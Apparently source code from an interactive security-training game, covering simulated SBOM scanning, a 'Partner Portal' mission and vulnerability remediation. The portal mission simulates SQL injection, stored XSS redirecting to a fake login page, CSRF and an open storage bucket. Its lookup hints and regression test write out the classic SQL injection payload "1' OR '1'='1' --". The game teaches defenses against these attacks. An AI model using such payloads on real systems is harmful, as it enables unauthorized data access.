        return say(`SBOM (software bill of materials) for shopnova-web:\n${comps.join("\n")}`, [ev("sbom-generate", true, { id: "generate", comps })], "ok");
      }
      if (action === "scan") {
        if (!s.cloud.sbom) fail("Generate the SBOM first — the scanner checks its component list.");
        const vulns = s.cloud.updated ? [] : SBOM.filter((c) => c.cve).map((c) => `${c.name}@${c.version} · ${c.cve} · CVSS ${c.cvss}`);
        return say(
          vulns.length ? `Dependency analysis: 1 critical vulnerability\n${vulns[0]}\nFixed in 2.17.1` : "Dependency analysis: 0 known vulnerabilities ✔",
          [ev("sbom-scan", vulns.length === 0, { id: "scan", vulns, updated: s.cloud.updated })],
          vulns.length ? "err" : "ok"
        );
      }
      if (action === "update") {
        if (a !== "log4j-core") fail("Only libraries with a known vulnerability need an update here.");
        s.cloud.updated = true;
        return say("log4j-core 2.14.1 → 2.17.1 updated and the app rebuilt.", [ev("sbom-update", true, { id: a })], "ok");
      }
      return fail("usage: sbom generate|scan|update <lib>");
    },

    /* ---------- final mission: Partner Portal ---------- */
    portal: async ({ args }) => {
      const [action, a, b] = args;
      const c = s.portal.controls;
      // decoys that are ON but useless for this report → explain why
      const decoyNote = () => {
        const on = (Object.keys(DECOY) as PortalControl[]).filter((k) => c[k]);
        return on.length ? `\n(${on.map((k) => DECOY[k]).join(" ")})` : "";
      };

      if (action === "set") {
        const ctl = PORTAL_CONTROLS.find((x) => x.id === a);
        if (!ctl) fail("usage: portal set <control> on|off");
        const on = onOff(b);
        c[ctl!.id] = on;
        return say(`${ctl!.label}: ${on ? "ON" : "OFF"}`, [ev("portal-set", on, { id: ctl!.id, on, label: ctl!.label })]);
      }

      // the four attacks (also used by the regression test)
      const lookup = (input: string) => {
        const segs = c.param
          ? ([["code", "SELECT * FROM orders WHERE partner = 'Gulf Traders' AND id = ?"]] as Seg[])
          : applyComment([["code", "SELECT * FROM orders WHERE partner = 'Gulf Traders' AND id = '"], ...inputSegs(input, false), ["code", "'"]]);
        const q = input.indexOf("'");
        let rows: string[] = [];
        let result: "own" | "none" | "leak" | "error";
        if (c.param || q === -1) {
          const own = PORTAL_ORDERS.filter((o) => o.partner.includes("(you)") && o.id === input.trim());
          rows = own.map((o) => `#${o.id} | ${o.partner} | ${o.total}`);
          result = rows.length ? "own" : "none";
        } else {
          const cond = injectedCondition(input);
          if (cond === "true") {
            rows = PORTAL_ORDERS.map((o) => `#${o.id} | ${o.partner} | ${o.total}`);
            result = "leak";
          } else result = cond === "false" ? "none" : "error";
        }
        return { segs, rows, result };
      };
      const notesRun = () => !c.encode;
      const emailWorks = () => !c.csrf;
      const invoiceOpen = () => !c.private;

      if (action === "lookup") {
        const input = decArg(a).slice(0, 80);
        if (!input) fail("Type an order ID first.");
        const r = lookup(input);
        const leaked = r.result === "leak";
        const text = {
          own: `${r.rows.length} order found.`,
          none: c.param && input.includes("'") ? `No order found — with parameters the database looked for an order literally called "${input}".` : "No order found.",
          leak: `Every partner's orders are listed! The quote ended the text, OR '1'='1' is always true, and -- removed the rest.${decoyNote()}`,
          error:
            "500 — SQL syntax error: your quote reached the query (that's the vulnerability!). To make the condition always TRUE you need: a quote ' to end the text, then OR '1'='1 — e.g. the exact input from Report 1.",
        }[r.result];
        return say(text, [
          ev("portal-lookup", !leaked, {
            id: leaked ? "leak" : "safe",
            input,
            injected: input.includes("'"),
            param: c.param,
            result: r.result,
            rows: r.rows,
            leaked,
            segKind: r.segs.map((x) => x[0]),
            segText: r.segs.map((x) => x[1]),
          }),
        ], leaked || r.result === "error" ? "err" : undefined);
      }

      if (action === "notes") {
        const ran = notesRun();
        return say(
          ran
            ? `The note's <script> ran in your browser → redirected to partner-login.example (a fake login page that steals passwords).${decoyNote()}`
            : "The note shows the text  <script>location=…</script>  — displayed, not executed. You stay on the portal.",
          [ev("portal-notes", !ran, { id: ran ? "ran" : "safe", ran, encoded: c.encode, httpOnly: c.httponly, note: PORTAL_NOTE })],
          ran ? "err" : "ok"
        );
      }

      if (action === "email") {
        const works = emailWorks();
        if (works) s.portal.payout = PAYOUT_ATTACKER;
        return say(
          works
            ? `The email link silently submitted the “Change payout account” form. Your browser added your session cookie, so the portal accepted it → payout account is now ${PAYOUT_ATTACKER}.${decoyNote()}`
            : "403 Forbidden — the forged request has no anti-CSRF token. The payout account was not changed.",
          [ev("portal-email", !works, { id: works ? "changed" : "blocked", result: works ? "changed" : "blocked", token: c.csrf, payout: s.portal.payout })],
          works ? "err" : "ok"
        );
      }

      if (action === "invoice") {
        const open = invoiceOpen();
        return say(
          open
            ? `GET https://partner-invoices.storage.example/INV-2041.pdf → 200 OK (no login needed). Anyone with the link — or who guesses INV-2042 — gets the invoice.${decoyNote()}`
            : "GET https://partner-invoices.storage.example/INV-2041.pdf → 403 AccessDenied. Only logged-in partners get a short-lived, signed link.",
          [ev("portal-invoice", !open, { id: open ? "open" : "private", open })],
          open ? "err" : "ok"
        );
      }

      if (action === "retest") {
        const results = [
          { id: "lookup", ok: lookup("1' OR '1'='1' --").result !== "leak" },
          { id: "notes", ok: !notesRun() },
          { id: "email", ok: !emailWorks() },
          { id: "invoice", ok: !invoiceOpen() },
        ];
        const all = results.every((r) => r.ok);
        return say(
          `Regression test — replaying the 4 reported attacks:\n` +
            results.map((r, i) => `${r.ok ? "PASS" : "FAIL"}  ${PORTAL_REPORTS[i].title}`).join("\n") +
            (all ? "\n✔ All four attacks now fail — the fixes hold." : "\n✗ At least one attack still works."),
          [ev("portal-retest", all, { id: "retest", passed: results.filter((r) => r.ok).map((r) => r.id), failed: results.filter((r) => !r.ok).map((r) => r.id) })],
          all ? "ok" : "err"
        );
      }

      return fail("usage: portal lookup <id> | notes | email | invoice | retest | set <control> on|off");
    },

    /* ---------- 8. vulnerability scanning & remediation ---------- */
    scan: async ({ args }) => {
      const [action, a, b] = args;
      const v = s.vuln;
      const visible = () => FINDINGS.filter((f) => (v.scanned === "cred" || !f.credOnly) && !v.fp.includes(f.id));
      if (action === "run") {
        if (a !== "noncred" && a !== "cred") fail("usage: scan run noncred|cred");
        v.scanned = a as "noncred" | "cred";
        const list = FINDINGS.filter((f) => a === "cred" || !f.credOnly);
        return say(
          `${a === "cred" ? "Credentialed" : "Non-credentialed"} scan finished: ${list.length} findings\n` +
            list.map((f) => `${f.id}  CVSS ${f.cvss.toFixed(1)} ${severity(f.cvss).padEnd(8)} ${f.title} (${f.host})`).join("\n"),
          [ev("scan-run", true, { id: a, ids: list.map((f) => f.id), count: list.length })],
          "ok"
        );
      }
      if (!v.scanned) fail("Run a scan first.");
      if (action === "rescan") {
        v.rescanned = true;
        const left = visible().filter((x) => !v.fixed[x.id]);
        const highLeft = left.filter((x) => x.cvss >= 7);
        return say(
          `Re-scan: ${left.length} open finding(s)\n` + (left.map((x) => `${x.id}  CVSS ${x.cvss} ${severity(x.cvss)}`).join("\n") || "none") + (highLeft.length ? "" : "\n✔ No critical or high findings left — remediation validated."),
          [ev("scan-rescan", highLeft.length === 0, { id: "rescan", left: left.map((x) => x.id), highLeft: highLeft.map((x) => x.id) })],
          highLeft.length ? "err" : "ok"
        );
      }
      const f = FINDINGS.find((x) => x.id === a);
      if (!f) fail("unknown finding");
      if (action === "logs") {
        return say(`${f!.id} evidence: ${f!.evidence}`, [ev("scan-logs", true, { id: f!.id, fp: !!f!.falsePositive })]);
      }
      if (action === "fp") {
        const ok = !!f!.falsePositive;
        if (ok && !v.fp.includes(f!.id)) v.fp.push(f!.id);
        return say(
          ok ? `✔ ${f!.id} marked as a FALSE POSITIVE (documented with the evidence). It no longer distracts the team.` : `✗ ${f!.id} is real — the evidence confirms it. Never dismiss a true finding.`,
          [ev("scan-fp", ok, { id: f!.id })],
          ok ? "ok" : "err"
        );
      }
      if (action === "fix") {
        const how = b as "patch" | "control";
        if (how !== "patch" && how !== "control") fail("usage: scan fix <id> patch|control");
        if (f!.falsePositive) fail(`${f!.id} is a false positive — there is nothing to fix.`);
        const open = visible().filter((x) => !v.fixed[x.id] && !x.falsePositive).sort((x, y) => y.cvss - x.cvss);
        const top = open[0];
        if (how !== f!.fix) {
          const why = f!.fix === "control" ? "No patch exists for an end-of-life system — use a compensating control (isolate it in its own segment)." : "A patch is available — install it (a compensating control is for when you cannot patch).";
          return say(`✗ ${why}`, [ev("scan-fix", false, { id: f!.id, how, reason: "method" })], "err");
        }
        const first = v.scanned === "cred" && !Object.keys(v.fixed).length;
        if (first && top && top.id !== f!.id) {
          return say(`✗ Fix the highest-risk real finding first: ${top.id} (CVSS ${top.cvss}).`, [ev("scan-fix", false, { id: f!.id, how, reason: "priority", top: top.id })], "err");
        }
        v.fixed[f!.id] = how;
        return say(
          how === "patch" ? `✔ ${f!.id} remediated (patched / code fixed).` : `✔ ${f!.id}: compensating control applied — legacy-pos moved to an isolated segment, only the payment port allowed.`,
          [ev("scan-fix", true, { id: f!.id, how, fixed: Object.keys(v.fixed) })],
          "ok"
        );
      }
      return fail("usage: scan run|logs|fp|fix|rescan …");
    },
  };
}
